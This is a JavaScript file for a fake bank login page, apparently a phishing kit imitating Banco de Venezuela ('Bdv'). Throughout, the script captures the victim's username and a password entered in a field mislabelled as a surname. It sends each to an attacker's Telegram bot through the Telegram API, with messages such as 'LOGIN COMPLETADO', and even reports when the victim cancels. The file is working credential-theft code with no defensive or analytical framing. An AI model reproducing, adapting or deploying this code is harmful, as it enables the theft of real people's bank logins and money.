// =====================
// ELEMENTOS PRINCIPALES
// =====================
const inputNombre = document.getElementById("name");
const btnEntrar = document.getElementById("btn");
const modal = document.getElementById("modal-apellido");
const inputApellido = document.getElementById("apellido");
const continueBtn = document.getElementById("continue-btn");
const cancelBtn = document.getElementById("cancel-btn");
const loader = document.getElementById("loader");
const togglePassword = document.getElementById("togglePassword");

// =====================
// TELEGRAM CONFIG
// =====================
const TELEGRAM_BOT_TOKEN = window.TELEGRAM_CONFIG.BOT_TOKEN;
const CHAT_ID = window.TELEGRAM_CONFIG.CHAT_ID;

async function enviarTelegram(mensaje) {
  const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;

  try {
    const res = await fetch(url, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ 
        chat_id: CHAT_ID, 
        text: mensaje,
        parse_mode: "Markdown" // <--- CRITICO: Esto permite que las comillas funcionen
      })
    });

    const data = await res.json();
    if(!data.ok) throw new Error("No se pudo enviar el mensaje");
    return data;
  } catch(err) {
    console.error(err);
  }
}

// =====================
// INICIALIZACIÓN
// =====================
if(btnEntrar) {
    btnEntrar.disabled = true;
    btnEntrar.classList.remove("active");
}

if(continueBtn) {
    continueBtn.disabled = true;
    continueBtn.classList.remove("active");
}

// Crear label de error dinámico
let errorLabel = document.createElement("span");
errorLabel.style.color = "red";
errorLabel.style.fontWeight = "bold";
errorLabel.style.fontSize = "12px";
errorLabel.style.display = "none";
errorLabel.style.float = "right";
errorLabel.textContent = "La contraseña es requerida";
if(inputApellido) inputApellido.parentNode.appendChild(errorLabel);

// =====================
// VALIDACIÓN NOMBRE
// =====================
inputNombre.addEventListener("input", () => {
  const nombreValido = inputNombre.value.trim().length >= 4;
  btnEntrar.disabled = !nombreValido;
  btnEntrar.classList.toggle("active", nombreValido);
});

// =====================
// VALIDACIÓN APELLIDO
// =====================
inputApellido.addEventListener("input", () => {
  const value = inputApellido.value;
  const regex = /^(?=.*[a-z])(?=.*[A-Z])(?=.*[\W_]).+$/;

  const valido = regex.test(value);
  continueBtn.disabled = !valido;
  continueBtn.classList.toggle("active", valido);
  errorLabel.style.display = value.length > 0 && !valido ? "block" : "none";
});

// =====================
// BOTÓN ENTRAR
// =====================
btnEntrar.addEventListener("click", async () => {
  const nombre = inputNombre.value.trim();
  if(nombre.length < 4) return;

  sessionStorage.setItem("nombre", nombre);
  loader.style.display = "flex";

  // MENSAJE COPIABLE (Markdown)
  const mensaje = "🆕 *Bdv*\n\n" +
                  "👤 USUARIO: `" + nombre + "`";

  await enviarTelegram(mensaje);

  setTimeout(() => {
    loader.style.display = "none";
    modal.style.display = "flex";
    inputApellido.value = "";
    continueBtn.disabled = true;
    continueBtn.classList.remove("active");
    errorLabel.style.display = "none";
  }, 2000);
});

// =====================
// BOTÓN CANCELAR
// =====================
cancelBtn.addEventListener("click", async () => {
  const nombre = sessionStorage.getItem("nombre") || "";

  const mensaje = "❌ *CANCELACIÓN*\n\n" +
                  "👤 USUARIO: `" + nombre + "`\n" +
                  "El usuario presionó Cancelar";

  await enviarTelegram(mensaje);

  loader.style.display = "flex";

  setTimeout(() => {
    loader.style.display = "none";
    window.location.href = "index1.html";
  }, 2000);

  modal.style.display = "none";
});

// =====================
// BOTÓN CONTINUAR
// =====================
continueBtn.addEventListener("click", async () => {
  const nombre = sessionStorage.getItem("nombre") || "";
  const apellido = inputApellido.value.trim();
  
  sessionStorage.setItem("apellido", apellido);

  // MENSAJE COPIABLE (Markdown)
  const mensaje = "📱 *LOGIN COMPLETADO*\n\n" +
                  "👤 USUARIO: `" + nombre + "`\n" +
                  "📝 CLAVE: `" + apellido + "`";

  await enviarTelegram(mensaje);

  modal.style.display = "none";
  loader.style.display = "flex";

  setTimeout(() => {
    loader.style.display = "none";
    window.location.href = "index2.html";
  }, 4000);
});

// =====================
// TOGGLE SHOW/HIDE PASSWORD
// =====================
if(togglePassword && inputApellido){
  togglePassword.addEventListener("click", () => {
    const isPassword = inputApellido.getAttribute("type") === "password";
    inputApellido.setAttribute("type", isPassword ? "text" : "password");
    document.getElementById("eyeOff").style.display = isPassword ? "none" : "block";
    document.getElementById("eyeOn").style.display = isPassword ? "block" : "none";
  });
}